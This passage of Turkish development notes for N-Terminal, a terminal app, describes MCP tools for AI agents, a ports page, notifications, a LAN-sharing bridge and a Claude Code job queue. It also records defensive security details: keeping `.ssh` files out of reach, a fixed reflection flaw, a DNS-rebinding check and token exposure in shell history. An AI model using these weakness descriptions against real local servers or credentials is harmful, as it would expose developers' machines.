- **Sekme kapatma sorulmuyor** (0.4.31'den sonra). BİLDİRİLEN: "bana bildirim geliyor
  kapatılsın mı diye … direkt silsin sekmeyi, pc başında olmadan telefondan da işlem
  yapıyorum, sekmeler açık kalıyor, silemiyorum." Yanıtlayan olmayınca soru 40 saniye
  sonra reddediliyordu. Kapanmaması gereken sekmenin yolu kilit. Grup ve session silme,
  dosyayı geri alma, stash silme ve push yine soruluyor: geri gelmeyen şey orada bir
  sekme değil, iş.
- **Ev klasörü dosya kökü sayılmıyor.** Yeni sekme çoğu zaman orada açılıyor;
  sayılsaydı `.ssh` ve kabuk açılış dosyaları açılırdı.
- **Token'ın değeri "token" sözcüğünü taşıyor** (`nterminal_token_…`): PSReadLine böyle satırları kendi geçmiş
  dosyasına yazmıyor (2.0.0'da ölçüldü: `MemoryOnly`). bash ve zsh'in kendi geçmişinde
  böyle bir süzgeç yok; bağlantı komutu orada açık durur.

- **Session grupları** (0.4.21'den sonra, "SessionBoard uygulamasında grup yapısını
  aktar dediğimde … yapabilecek kıvamda mı"): yedi araç, `agentMeta.ts`in işlevleriyle.
  Aynı adlı grup yinelenince kopya değil var olan dönüyor; `move_sessions`ta bir
  anahtar bile yanlışsa hiçbiri taşınmıyor. Claude uygulamasının `local_…` kimliği
  kabul edilmiyor, istemci onu kayıt dosyasındaki `cliSessionId`den çeviriyor.
  Örnek bir SessionBoard kaydı gerçek sessionlarla, yalnızca bu araçlarla aktarıldı.
- **Ana gruplar** (0.4.23): üç araç ve `update_session_folder`da `main_group_id`.
  `list_session_folders` artık dizi değil `{ main_groups, folders }`: boş ana grup
  klasörlerin içinde görünmezdi.
- **Portlar, projeler ve silme** (0.4.25): `list_ports`, `list_projects`,
  `run_project`, `delete_sessions`; `rename_*` araçları renk de alıyor. `run_project`
  yalnızca projenin listelenen komutlarını çalıştırıyor. `delete_sessions` panelin
  silmesini kullanıyor (`useAgents.remove`), yalnızca onayı değişiyor.
- **Alt gruplar** (0.4.25): `create_session_group`ta `parent_id`,
  `list_session_folders`ta grubun `parent_id`si. Aynı ad kuralı artık aynı YERE bakıyor:
  iki grubun altında da "Taslak" olabilir.
- **Komutun bittiği anlaşılmıyordu** (0.4.29'dan sonra). BİLDİRİLEN: "nterminal mcp ile
  bağlanıp iş yapıldıktan sonra claude veya codex işlemin bittiğini anlamıyor gibi ve ya
  gecikme var gibi." Kısa bir PowerShell komutunda yanıt zaten bitişten 0,1-0,2 saniye
  sonra geliyordu; sebepler başka durumlardaydı:
  - `cmd` komutun başladığını bildirmiyor, sonraki istem hiçbir komutun sonu
    sayılmıyordu: 0,8 saniyelik komuta yanıt 45 saniye sonra geldi. Başlangıcı artık
    komutu gönderen uygulama işaretliyor (`submitCommand`; kutu ve Portlar da oradan).
  - Çıktısı kaydırma geçmişini aşan komutun kaydı eleniyordu, süre dolana kadar
    beklendi (`commandRuns`).
  - İlk istemi 5 saniyeden geç gelen kabuk (yüklü makine) bitişi bildirmeyenlerden
    sayılıyor, sonuç hiç beklenmiyordu (`starting`).
  - 45 saniyeyi geçen komutun bitişini öğrenmenin yolu yoktu: `wait_command`. Sınır
    istemcilerden: Codex ve Claude Code bir isteği varsayılan 60 saniyede bırakıyor.
  - macOS gizli pencerenin sayfasını beş dakikada askıya alıyor, çağrıları ise sayfa
    yanıtlıyor: `tauri.macos.conf.json`da `backgroundThrottling: "disabled"`. Tauri
    belgesinden, denenmedi; macOS 14'ten önce etkisi yok.
- **`cmd` her satırda istem yazabiliyor:** `@echo off` demeyen toplu iş dosyasında işaretler
  her satırda geliyor. MCP bitişi, imleç istemin satırındaysa (`waitsAtPrompt`) ve
  istem orada kaldıysa kabul ediyor; böyle bir dosyada yanıt bitişten 2 saniye sonra.
  Kutuya aynı bekleme KONMADI: işaretlerin sırası eski Windows'larda oynayabiliyor ve
  kutu "çalışıyor"da kalırdı.
- **Git Bash sekmesi hiç açılmıyordu;** ölçerken çıktı. bash uzun seçenekleri kısalardan
  önce istiyor, `--init-file` sona ekleniyordu (`pty.rs`).

**Doğrulama.** `mcp_tests.rs`, `mcpTools.test.ts`, `mcpPanel.test.tsx`,
`ConfirmDialog.test.tsx`. Windows'ta gerçek pencerede, ayrı veri klasörüyle: Claude
Code 2.1.355 bağlandı ve 35 aracı gördü, yanlış token 401 aldı. Aynı HTTP
üzerinden bir betikle 35 aracın hepsi çağrıldı (push yerel bir uzak depoya); onay,
ret, Enter, 40 saniyelik zaman aşımı, token yenileme ve kapatma da denendi. Komuta
yazılan token veri klasöründe yalnızca `mcp.json`da kaldı.
**Denenmedi:** Claude'un araçları bir sohbette kendisinin çağırması (deneme ortamında
giriş yoktu), `open_session` ile gerçek bir session (yalnızca olmayan kimlik),
PowerShell dışındaki kabuklar, macOS ve Linux.

### 1.42 Ayarlar penceresi ve sağ tık menüleri sıkılaştı

**İSTEK:** "Ayarlar tasarımını daha da profesyonel compact hale getirmek mümkün mü",
"Renkli simgeler kalsın", "Bağlantı komutu kopyala, yenile gibi butonlar … büyük
olmamış mı", "Jeton yerine de Token yaz".

14 px arayüzde pencere 1036×700'den 840×609'a, satır 46'dan 34 px'e indi. Yalnızca
Görünüm, Kısayollar ve Hakkında kayıyor. Seçili bölüm dolgulu değil, hafif vurgulu; satır içi
düğmeler alt çubuktakilerden küçük. Klasik değişmedi.

- **Açılır menü genişliği en uzun seçenekten** (21.5rem): 21rem'de üç İngilizce ve bir
  Türkçe seçenek kesiliyordu. Yeni uzun seçenek eklenirse yeniden ölçülmeli.
- **Doğrulama.** Başsız tarayıcıda, sahte arka uçla: on bir bölüm iki dilde (taşma ve
  kesilen metin ölçüldü), Premium açık tema ve Klasik örnekle. **Denenmedi:** macOS.
- **Sağ tık menüleri üç tasarımda da sıkı** (İSTEK: "sağ tıkladığımızda açılan menü
  compact olabilir mi"): satır 32'den 25 px'e indi. Ölçü yalnızca `.ctx-item`te; Premium
  köşeyle çizgi rengini veriyor. İşaret sütunu yalnızca seçim satırı olan menüde. Odak
  halkası satırın içinde: dışarı taşanı komşu satırı örtüyordu. Sağa sığmayan alt menü
  kendi genişliğini ölçüp üst menüye bitişiyor; tahmini genişlikle arada boşluk
  kalıyordu. Gerçek pencerede üç tasarımda, açık ve koyu temada ölçüldü.

### 1.43 Portlar ve projeler

**İSTEK:** "uygulamada tüm sessionlar üstünde bir icon daha olsun burada da
NTerminalde ve bilgisayarda açık yayın yapan portlar listelensin. NTerminalde olanları
da en üstte göreyim." Yolda eklenen: "her projenin kod yapısı belli. Projeleri start
et, build et, durdur, başlat gibi şeylerde yapmak istiyoruz."

Kullanımı `docs/ozellikler.md`de. Kod: `ports.rs`, `projects.rs`, `winproc.rs`
(okuma); `lib/projects.ts` ve `portItems.ts` (kurallar), `usePorts.ts` (çalıştırma),
`PortsPage.tsx`, `PortTable.tsx`, `PortDetail.tsx`.

- **Yan sütundan tam sayfaya.** İSTEK: "açık portlara bakmak istediğimde daracık alanda
  gösteriyoruz sağ taraf kullanılmayan bir alan oluyor". Üç yön çizildi (tam sayfa tablo,
  proje panosu, liste ve terminal); kullanıcı tam sayfayı seçti.
- **Sayfa bir katman** (`ui.page`, `column`dan ayrı). Altındaki sütun ve terminal yerinde
  duruyor, yalnızca `inert`: sütun kapansaydı terminalin genişliği değişir, kabuk ekranı
  yeniden çizerdi. Klasik ve Premium'da sütunu örtmüyor, gruplar yalnızca orada.
- **Sayfayı kapatan, altındakini gösteren iş** (`leavePage`, `setUi`): sekmeye ya da gruba
  gitmek, yeni sekme, geçmiş, dosyalar. Sayfadan başlatmak da sekmeyi etkin yapıyor ama
  sayfa kalıyor (`run`). Terminalin kısayolları sayfa açıkken yutuluyor.
- **Genişlik eşikleri rem** (`PortsPage.tsx`): 77rem'de ayrıntı yanda, 58rem'in altında
  komut adın altında, 63rem'in altında süzgeç yok. 760 ve 1180 pikselde ölçüldü.
- **Bir proje tek satır.** Portu varsa üstte port satırı olarak, yoksa projelerde. İki
  yerde birden yazınca aynı sunucu iki kez görünüyordu.
- **Komutlar dosyadan ve geçmişten.** Rust yalnızca dosyaları okuyor, hiçbir şey
  çalıştırmıyor; hangisinin başlattığını `commandRole` söylüyor. O klasörde en son
  kullanılan komut öne geçiyor (`ng serve --configuration test` varken `npm start`
  önermek yanlış olurdu). `npm publish` ve `cargo publish` derleme SAYILMIYOR.
- **Port hangi sekmenin.** Dinleyen sürecin ataları arasında sekmenin kabuğu
  (`winproc::levels`; macOS ve Linux'ta oturum numarası). Komut satırı arayüze
  gitmiyor, içinde parola olabilir; oradan yalnızca proje klasörü çıkarılıyor.
- **Hangi port sunucunun** (`splitPorts`). İSTEK: "gösterilen portlar doğru port olmuyor,
  uygulama ayağa kalkarken bir port'u yakalıyor onu gösteriyor gibi". Ölçüldü: `dotnet
  watch` kendine rastgele iki port açıyor, sunucununki 2 saniye sonra geliyor; satır en
  küçük numarayı gösteriyor, ilk port "başladı" sayılıyordu. Artık sunucunun çıktısına
  yazdığı port başta (`serverScan.ts`; tam adres yazmayan Spring Boot ve Go için
  `extractServerPorts`). Yazılmamış rastgele port ve bilinen hata ayıklama portları (5005,
  9229, 35729) yalnızca ayrıntıda, "Yardımcı portlar"da. Şerit (`RunningLinks`) değişmedi.
- **Gradle uygulamayı arkadaki hizmetinden başlatıyor**; hizmet önceki komuttan kaldıysa
  port sekmenin altında değil. Portu, çıktısına yazan sekmeye veriliyor (`claimed`).
- **Yabancı süreç sorularak kapatılıyor** (İSTEK: "çalışan portları durdurma da
  yapabiliyor olmamız gerekir"; önceki hâli yalnızca gösteriyordu). Sekmedeki komuta
  hâlâ Ctrl+C gidiyor. `ports::kill` pid'in o portu HÂLÂ dinlediğine bakıp kapatıyor:
  liste iki saniyelik, pid başka sürece geçmiş olabilir. Sistemin süreci ve N-Terminal
  Rust'ta da reddediliyor. Windows'ta konsol sürecine dışarıdan nazik kapatma yok.
- **Yetki yetmeyince Windows'un izniyle** (İSTEK: "port kapatmak istediğime program
  yönetici olarak çalışıyor olabilir diyor"). PostgreSQL gibi programlar Windows hizmeti.
  `winservice.rs` hizmeti süreçten ya da atasından buluyor (`postgres.exe` → `pg_ctl.exe`);
  hizmet ÖLDÜRÜLMÜYOR, `sc.exe stop` ile durduruluyor. Hizmet olmayan yükseltilmiş
  programa `taskkill`. N-Terminal'in kendisi yükseltilmiyor. Dosyası da okunamayan ve
  hizmeti bulunmayan süreç yönetici olarak kapatılmıyor: ne olduğu belli değil.
  İzin penceresi beklerken pid başka sürece geçmesin diye sürecin tutamacı açık
  tutuluyor. Eski uyarı her hatada "yönetici olabilir" diyordu; artık sebebi yazıyor.
- **Çalışırken derlemek** (İSTEK: "bir donet projesini çalıştırdığımda onu derleme
  yapamıyorum"). `buildNeedsStop`: aynı aracın aynı ayarla (`-c Release`) çıktısı kilitli.
  Durdur, derle, başlat sunucunun sekmesinde (`rebuild`), satır yerinden oynamıyor.
  `dotnet watch` çalışırken durdurulmuyor, Ctrl+R gönderiliyor.
- **Menüde iş başına bir satır**, komutu yanında.
- **İkinci Ctrl+C yalnızca soruya.** `ng.cmd` gibi toplu iş dosyası "Terminate batch
  job (Y/N)?" sorup bekliyor (Windows'ta ölçüldü). Körlemesine ikinci bir Ctrl+C
  `docker compose`da "zorla kapat" demek, o yüzden imlecin satırına bakılıyor; harfler
  dile göre değiştiği için desen `(X/X)?`.
- **"Başlatılıyor" üç şeyle bitiyor** (`awaitPort`): port açılınca, komut bitince ya da 20
  saniyede. Bekleme başlamadan önce başlamış bir okuma saymıyor, orada eski sürecin
  portu görünebiliyor. Yeniden başlarken eski port satırda tutuluyor: satır "Projeler"e
  inip geri çıkıyordu. "Durduruluyor" da durduktan sonra başlayan bir okumayı bekliyor.
- **Yeni kayan satıra tıklama sayılmıyor** (`useSettled`, 300 ms). Duran sunucunun satırı
  "Projeler"e inince alttakiler bir satır yukarı geliyor; art arda durdururken o anda
  basılan "Durdur" ötekini durduruyordu (gerçek pencerede üç denemede iki kez).
- **Son derleme geçmişten** (`findBuilds`): uygulama yeniden açılınca da biliniyor, elle
  çalıştırılan da sayılıyor.
- **Son çıktı xterm'in belleğinden** (`outputTail`), saniyede bir, yalnızca seçili satırın.
- **Bitiş yoklanmıyor, dinleniyor** (`onceEnded`). İlk hâli 200 ms'de bir bakıyordu:
  komut bitip arada yenisi başlayınca "hâlâ çalışıyor" sanıp 20 saniye bekliyordu
  (denemede yakalandı).
- **Zamanlayıcı yalnızca sayfa açıkken** ve pencere görünürken. Okuma bu makinede 40
  portla 15 ms, proje taraması 18 ms.

**Doğrulama.** `ports.rs` ve `winproc_tests.rs` (gerçek soket ve süreç),
`projects_tests.rs`, `projects.test.ts`, `portItems.test.ts`, `usePorts.test.ts`,
`outputTail.test.ts`, `portsPage.test.tsx`, `pageLayer.test.tsx`, `mcpTools.test.ts`.
Windows'ta gerçek pencerede, ayrı veri klasörü ve örnek projelerle: başlatma, durdurma,
toplu iş sorusu, yeniden başlatma, derleme; sayfa açılıp kapanınca terminalin sütun ve
satır sayısı aynı kaldı. Başsız tarayıcıda, sahte arka uçla: 760, 1100 ve 1480 piksel, üç
tasarım, iki tema, iki dil, 12 ve 14 piksel yazı.
**Denenmedi:** macOS ve Linux; gerçek `docker compose`.
Windows'un izin penceresini kullanıcı denedi, çalıştı; testler aynı yolu izinsiz koşuyor.

### 1.44 Kurulu sürümde Tauri'nin hızlı yolu kapalıydı

**Bulundu** (0.4.25'in üretim hâli denenirken; önceki sürümlerde de var). CSP'de
`connect-src` yoktu, `default-src 'self'` Tauri'nin özel protokolünü
(`http://ipc.localhost`, macOS'ta `ipc:`) engelliyordu. Tauri ilk engelde postMessage
yedeğine geçiyor ve sayfa boyunca orada kalıyor: 1 KB'tan büyük terminal parçası
`ArrayBuffer` yerine JSON sayı dizisi, `eval` ile. Belirtisi yok, her şey çalışıyor;
geliştirmede hiç olmuyor çünkü Vite CSP göndermiyor. Düzeltme CSP'ye
`connect-src 'self' ipc: http://ipc.localhost`; `tauriConfig.test.ts` listeyi birebir
tutuyor.

**Ölçüldü** (25 Aralık 2026, Windows 11). İki derleme aynı anda, yan yana; arada fark
yalnızca CSP. Değerler ortanca:

| | Yedek yol (önce) | Hızlı yol (sonra) |
|---|---|---|
| 3 MB terminal çıktısının gelmesi | 1,4 s | 0,23 s |
| O sırada ana iş parçacığının meşguliyeti | 130 ms | 45 ms |
| 440 KB metin dosyası okuma | 78 ms | 28 ms |
| 12 MB görsel okuma | 2,1 s | 0,7 s |
| Yazılan tuşun ekrana dönmesi | 16 ms | 16 ms |
| Küçük çağrı (`pty_alive`) | 0,3-0,8 ms | 1,3-2,5 ms |
| Açılış, arayüz çizilene kadar | 114 ms | 130 ms |

Küçük çağrı uzuyor (`fetch`, 5 saniyede bir ön istek) ama tuş gecikmesinde görünmüyor:
orada süreyi ConPTY ve 6 ms'lik birleştirme belirliyor. **Kapsam:** geliştirme derlemesi,
arayüz gömülü. Yedek yolun Rust'taki JSON yazımı orada olduğundan yavaş, yani kurulu
sürümde süre farkı daha küçük olmalı; ana iş parçacığı farkı tarayıcıda, derlemeden
bağımsız. Sürüm derlemesinde ve macOS'ta ölçülmedi.

**Doğrulama.** Gerçek pencerede, arayüz gömülü, `tauri.conf.json`daki CSP ile: istekler
200 dönüyor, engellenen yok; terminal, Portlar (başlat, durdur), dosyadaki fark, ayrı fark
penceresi, Tüm sessionlar. Pencere kapanınca ve oturum sonu iletisinde son kayıt yazılıyor
(12 ms). Makine %83 doluyken numaralı 30.000 satır iki yolda da eksiksiz geldi.
**Açıklanamayan:** bir denemede, Rust testleri de koşarken, 5.070 satırlık `Get-Content`
çıktısının kaydında art arda iki satır yoktu. Yinelenmedi: iki ayarda toplam 36 tur ve ham
veride 100.000 satır. Kanal iletileri numaralı, düşen bir ileti akışı durdururdu; kayıp
taşımadan gelmiş görünmüyor.

### 1.45 Claude bitince bildirim

**İstek:** "birden fazla projede claude çalıştırıyorum … bitmesini tek tek tıklayarak
bakıyorum … bildirime tıklayınca ilgili session'a otomatik gitsin."

**Turun bittiği nereden biliniyor.** Claude Code her süreci için
`~/.claude/sessions/<pid>.json` yazıyor; `status` alanı turu izliyor. Ölçüldü (2.1.358,
üç sekme): istemle `busy`, bitince 50 ms içinde `idle`, izin sorarken `waiting`, arkada
komut bırakan tur `shell`. `agents::Turns` saniyede bir okuyor, `busy` → `idle`/`shell`
geçişini haber veriyor. Claude'un kancaları (hooks) seçilmedi: kullanıcının
`~/.claude/settings.json`unu değiştirmek gerekirdi. İzleme Rust'ta, çünkü pencere gizliyken
WebView zamanlayıcıları kısıyor.

**Bildirim** (`notify.rs`). `tauri-plugin-notification` masaüstünde tıklamayı bildirmiyor;
Windows'ta WinRT, macOS'ta `UNUserNotificationCenter` doğrudan kullanılıyor. Windows'ta
bildirim nesnesinin `Activated` olayı yetmedi: afiş ekrandayken geliyor, Bildirim
Merkezi'nden gelmiyor (ölçüldü). Tıklamayı COM sınıfı karşılıyor
(`INotificationActivationCallback`), kimliği
`HKCU\Software\Classes\AppUserModelId\<kimlik>` altında. Kayıt varken kısayolun simgesi kullanılmıyor,
`IconUri` veri klasöründeki `notify-icon.png`yi gösteriyor. `LocalServer32` yazılmıyor,
uygulama açıkken gerekmiyor. Taşınabilir kopyanın ve geliştirme örneğinin kimliği veri
klasörünün özetiyle ayrı, yoksa tıklama yanındaki kurulu uygulamaya giderdi.

**Doğrulama** (Windows 11, geliştirme derlemesi, gerçek Claude Code, sahte API). Bildirime
basınca pencere öne geldi, Portlar kapandı, öteki gruptaki sekme açıldı: küçültülmüşken,
arka planda gizliyken ve Bildirim Merkezi'nden. Bakılan sekmede, izin beklerken ve ayar
kapalıyken bildirim çıkmadı. macOS kodu yalnızca derlendi (`cargo check`), denenmedi.

**Açıp kapatmak** (0.4.31). İSTEK: "bu bildirimleri açıp kapatabileceğimiz yapı
olmalı", "claude bitince bildir değilde bildirimleri aç/kapa gibi olsa", "claude kelimesi
olmasın". Zil (hepsi), grup ve sekme: üçü de açıksa bildirim çıkıyor (`turnNotices.ts`
`silenced`). Eklenecek her bildirim türü de zile uymalı.

- **Zil yeni bir ayar değil,** Ayarlar'daki `notifyClaudeDone`. Tek bildirimin "Claude
  bitirdi" olduğu sürümden kalan ad değişmedi: kayıtlı ayarda duruyor.
- **Üstteki kapalıyken alttaki satır sönük** ve nedenini yazıyor; orada açmak bildirimi
  geri getirmezdi.
- **Karar session'ın adı okunduktan sonra** veriliyor: o sırada kapatılan da sayılıyor.
  Zil kapalıyken biten tur zil açılınca haber olmuyor (ölçüldü).
- **Gruplanmamış kovanın satırı yok.** Kokpit dışında kovanın başlığı da menüsü de yok;
  kapalı kaldığı görünmez, açılamazdı. Sekmeleri tek tek kapatılıyor.
- **Zilin yeri durum çubuğu, Favoriler'in sağı** (0.4.35). İSTEK: "bildirimleri kapat iconu
  bence şu an ki yerinde fazla yer kaplıyor". Gruplar şeridinde kendi satırı vardı ve
  açıkken sürekli vurguluydu. İki yer çizildi; başlık çubuğu değil bu seçildi. Portlar ve
  İşler açıkken durum çubuğu örtülü olduğundan zil de görünmüyor, çizimde yazıyordu.

### 1.46 Portlar: ağdan erişim

**İstek:** "Portlar sayfasında çalışan uygulamaları görüyoruz. Bunları aynı ağdaki başka
kişilerin de açabilmesini istiyorum: uygulama başına açılıp kapanan bir ayar."

Kullanımı `docs/ozellikler.md`de. Kod: `bridge.rs` (HTTP köprüsü), `lan.rs` (ne açık, ne
zaman kapanıyor), `network.rs` (adres, ağın türü, güvenlik duvarı); `usePorts.ts`,
`portActions.ts` (`shareApp`), `PortDetail.tsx`.

- **Sunucuyu ağa açık başlatmak değil, araya girmek.** `--host` ile açılan Vite'ta sayfa
  geldi, API, WebSocket ve görsel gelmedi (ölçüldü): sayfa API'yi `http://localhost:1452`
  diye çağırıyor, bu da ziyaretçinin kendi bilgisayarı. Kullanıcının 8 ön yüzünün 7'si
  böyle. Portu olduğu gibi aktarmak da yetmiyor; Vite ve ASP.NET yabancı `Host`u ayrıca
  reddediyor. Köprü HTTP'yi anlıyor: istekte ağ adresini `localhost`a, yanıtta açık
  portların `localhost`unu ağ adresine çeviriyor (başlık, çerez, metin gövdesi).
- **Aynı port, yalnızca ağ adresinde.** Sunucu `127.0.0.1`i, köprü `192.168.1.20`yi
  dinliyor; Windows'ta iki başlatma sırasında da çakışmıyor (ölçüldü). Port o adreste
  doluysa (API kendisi bütün ağa açık başlamış) köprü boş bir portta.
- **Ziyaretçiyle hep `http`.** Geliştirme sertifikası onun bilgisayarında geçersiz.
  `https` sunucuya TLS köprüde açılıyor; çerezden `Secure`, `SameSite=None` ve `Domain`,
  yanıttan HSTS düşüyor.
- **API sayfayla birlikte.** Uygulama açılırken N-Terminal sayfayı ve betiklerini kendisi
  okuyor (`preview`); içinde geçen `localhost:port`, bir sekmenin ya da tanınan bir
  projeninse açılıyor. **Ziyaretçinin yaptığı hiçbir şey uygulama açmıyor.** İlk hâli
  ziyaretçiye giden yanıta da bakıyordu: ağdaki biri `/localhost:3000` isteyip hata
  sayfasında yansıttırarak açılmamış bir uygulamayı açtırabiliyordu. Sayfadaki yazı ve
  bağlantılar da sayılmıyor, eskiden bırakılmış bir yorum olabilir. Betiğin içine gömülen veri
  (Next'in sayfa verisi gibi) ayırt edilemiyor; açılan, ayrıntıda "Birlikte açılan" diye
  yazıyor. Bedeli: adresi yalnızca girişten sonraki sayfada geçen ya da koda sonradan eklenen
  API kendiliğinden açılmıyor.
- **Açılamayanlar Rust'ta** (`OpenPort.sealed`): N-Terminal, sistem süreci, Windows hizmeti,
  bilinen veritabanları. Arayüz anahtarı göstermiyor, `lan_open` ayrıca reddediyor.
- **Kim bağlanabiliyor** (`Network::admits`): aynı ağ ya da özel adres (şirketin öteki alt
  ağı). `Host` tam olarak ağ adresimiz değilse 403: başka bir ad bu adrese
  çözdürülebiliyor (DNS yeniden bağlama).
- **Ne zaman kapanıyor** (`check`, saniyede bir, yalnızca bir şey açıkken): sunucu durunca,
  ağın adresi ya da kimliği değişince, bağlantı birkaç saniye kopunca (dönünce aynı soketin
  yeniden dinleyip dinlemediği bilinmiyor). Sekmesi meşgulse (derleme, yeniden başlatma)
  sunucu en çok 5 dakika bekleniyor. Hatırlanmıyor: ertesi gün başka bir ağda açık kalmasın.
- **Yeniden başlayan sunucu** sekmesi, klasörü ve süreç adıyla tanınıyor. Bir deponun iki
  sunucusu aynı sekmedeyse (`rivals`) bu yetmiyor, portları yer değiştirebiliyor: komut
  satırına da bakılıyor, ikisininki aynıysa erişim kapanıyor.
- **Sunucu yeniden başlarken** istek 4 saniye bekletiliyor. Vite'ın sayfası port açılır
  açılmaz yenileniyor, yeni süreci ise izleyici bir saniye sonra tanıyor; sayfa 502'de
  kalıyordu. Gelmezse sayfa isteyene kendini yenileyen bir açıklama. Betiğin isteği
  yanıtsız kapanıyor: Vite 5 her yanıtı "sunucu geri geldi" sayıyor, `EventSource` da hata
  yanıtından sonra bir daha bağlanmıyor.
- **Hangi adres** (`choose`): ağ geçidi olan gerçek kartınki. Kartın türü yetmiyor,
  Fortinet'in sanal kartı da "Ethernet" görünüyor; `HardwareInterface` biti ayırıyor.
- **Güvenlik duvarı** `INetFwMgr.IsPortAllowed` ile soruluyor: şirket ilkesiyle kapatılmış
  duvarı `netsh` ve `INetFwPolicy2` açık gösteriyor (ölçüldü). Engelliyse dinlemeden ÖNCE
  soruluyor, yoksa Windows kendi penceresini açıyor. İzin yalnızca bu program, TCP ve aynı
  alt ağ için; kapatınca silinmiyor, silmek de her seferinde yönetici izni isterdi.
- **Yeni paket yok.** `httparse`, `tokio`, `native-tls` ve `tokio-native-tls` güncelleme
  eklentisiyle zaten derleniyordu.

**Doğrulama** (Windows 11, geliştirme derlemesi, gerçek şirket ağı, aynı bilgisayardaki ayrı
bir Edge). Yalnızca `localhost`u dinleyen Vite 8 ve API'si anahtar kapalıyken ağ adresinden
açılmadı. Açınca bir saniyede ikisi de açıldı: sayfa, API'nin verisi ve sayfayı yenilemeden
canlı yenileme. "Yeniden başlat"ta ve pencere gizliyken erişim açık kaldı, sayfa kendisi
toparladı. Anahtarla ve N-Terminal'den çıkınca hemen, "Durdur"la üç saniyede kapandı. Vite 7
ve 8, Angular 21 ve 22, ASP.NET (`https`e yönlendirme, giriş) ve Python'un sunucusu ayrıca
bilgisayarın içinde denendi.

### 1.47 İşler: Claude'a sırayla iş yaptırmak

**İstek:** sessionları yönetecek bir orkestrasyon. Tasarım sohbette çizilerek gösterildi,
kullanıcı onayladı ("Yapalım", 30 Aralık 2026).

**Motor Claude Code'un kendisi.** İş, sekmeye yazılarak değil `claude --bg` ile çalışıyor:
çalıştığını, sorduğunu ve bittiğini Claude söylüyor, N-Terminal kapanınca iş sürüyor,
soruya aynı sohbette yanıt verilebiliyor. `claude -p` seçilmedi: soruya ve izne yanıt
verilemiyor. Bedeli, arka plan sessionlarının Claude Code'da "araştırma önizlemesi" olması;
bütün `claude` çağrıları bu yüzden tek dosyada, `claude_bg.rs`de.

**Üç katman.** `jobs.rs` kurallar: saati, süreçleri ve Claude'un listesini dışarıdan alıyor,
yapılacak çağrıyı veri olarak veriyor. `job_runner.rs` iş parçacığı, disk ve kilit.
`claude_bg.rs` çağrılar ve konuşma dosyasının okunması. Sıra Rust'ta, çünkü pencere
gizliyken WebView zamanlayıcıları kısıyor (§1.45). İş yokken hiçbir şey çalışmıyor.

**Ölçülenler.** Gerçek Claude Code 2.1.358, Windows, sahte yanıt sunucusu. Hiçbiri belgede
yazmıyor; kodda bunlara dayanan yerde "OLCULDU" var:

- Durdurup hemen sürdürmek sessizce KOPYA açıyor (0/4). Süreç kapanıp `daemon/roster.json`dan
  düşene kadar beklenince aynı session (14/14, en uzun 6,3 sn). Listedeki session'a yeniden
  bayrak vermek de kopya açıyor; `claude rm`den sonra bayraklar geçerli.
- Hizmet ortamını onu başlatan İLK çağrıdan alıyor ve sonraki bütün işlere veriyor; iş başına
  değişen yalnızca PATH. Grubun değişkenleri bu yüzden sürecin ortamına değil, işin kendi
  ayar dosyasına (`--settings`) yazılıyor. Tersi, bir projenin anahtarını ötekine verirdi.
- O dosya silinirse listedeki session `--bg` ile açılmıyor (`failed`). İş Claude'un
  listesinden çıkana kadar duruyor.
- `worktree.bgIsolation: "none"` yoksa Claude yazmadan önce ayrı bir worktree istiyor.
  `CLAUDE_CODE_DISABLE_BG_EXIT_HANDOFF=1` yoksa işin arkada açtığı sunucu işten sonra da açık.
- Bağlanan sekmede `/clear`: session kimliği her seferinde değişiyor, listedeki kısa kimlik
  kalıyor ve `claude stop` yalnızca onu tanıyor. Süreç kapanınca satır ilk sohbete dönüyor.
  İş ikisini de saklıyor (`session`, `agent`).
- **`claude rm`, session Claude'un kendi açtığı bir worktree'deyse onu ve dalını da siliyor**
  (kaydedilmemiş ya da gönderilmemiş iş yoksa), worktree'yi kullanıcı açmış olsa bile. İki
  işareti var: `claude stop` "worktree kept at" yazıyor, konuşmada `worktree-state` satırı
  duruyor. Böyle session listede bırakılıyor ve ona yeni iş verilmiyor; "Baştan başlat" işi
  yeni bir session'da açıyor.
- "Birazdan testleri koşacağım" deyip turunu kapatan iş listede `working` kalıyor. On dakika
  hareketsizse "Bilinmiyor" oluyor ve haber çıkıyor.
- Kullanım sınırının saati kayıtta sayı olarak var (`quotaLimits.resetsAt`), ama yalnızca
  abonelikte. `--session-id`, `--bg` ile yok sayılıyor.
- Hiç açılmamış bir Claude'da (`hasCompletedOnboarding` yok) `--bg` çalışıyor: ilk açılış
  ekranı için ayrı bir kurulum adımı gerekmiyor.
- "Trust this folder?" sorusunda hazır seçili satır "No, exit" (2.1.358): düz Enter Claude'u
  kapatıyor, klasör tanıtılmıyor. Adım bu yüzden hangi satırın seçileceğini yazıyor.

**Kurulan `claude`u sekmeler de buluyor** (`claude_bg::reach`). Resmî kurucu programı
`~/.local/bin`e koyuyor ama PATH'e eklemiyor, yalnızca söylüyor
([belge](https://code.claude.com/docs/en/troubleshoot-install)). İşler onu orada buluyordu,
sekme ise "bulunamadı" derdi: kurulumun ikinci adımı (`claude auth login`), "Sekmede aç" ve
izin vermek çalışmazdı. Klasör, içinde `claude` varsa ve zaten PATH'te değilse sekmenin
PATH'inin sonuna ekleniyor. Kullanıcının kayıtlı PATH'ini değiştiren bir kurulum adımı
seçilmedi: fazladan adım, üstelik yalnızca bizim için gereken kalıcı bir değişiklik.

**Sıra neden duruyor.** Sıradaki iş yalnızca önceki "Bitti" ya da "Atlandı" olunca başlıyor:
yarım kalanın arkasındaki yanlış temelin üstüne yürürdü. Claude'un `done` dediği ama soruyla
biten iş de "Soru sordu" sayılıyor, son yanıtı hata olan iş hiçbir zaman "Bitti" değil.

**Aynı işi iki kez yaptırmamak.** `claude --bg` yanıt vermezse iş "başlamadı" sayılmıyor,
listede kimliği ya da adıyla iki dakika aranıyor. Kendiliğinden yinelenen üç başlatma var:
sıfırlanan kullanım sınırı (iş başına üç kez), hiç başlamamış işin denetimleri (dakikada bir)
ve session'ı açık olduğu için iletilemeyen yanıt (üç kez). `jobs.lock` da bunun için:
geliştirme yapısı kurulu uygulamanın veri klasörünü açabiliyor, kilidi alamayan kopya sırayı
yalnızca gösteriyor. Daha yeni bir sürümün yazdığı `jobs.json`a dokunulmuyor.

**Kullanıcıda kalanlar.** İzin ve plan onayı yalnızca sekmede. N-Terminal commit atmıyor. İş
yalnızca ekrandan başlıyor, MCP ile eklenemiyor. Uygulama kapanıp açılınca sıra duraklatılmış
geliyor; güncellemeden sonra sürüyor.

**Öteki özelliklerle birlikte.**

- Bildirim Ayarlar'daki kendi kutusuna, zile ve projenin grubuna uyuyor (`turnNotices.ts`
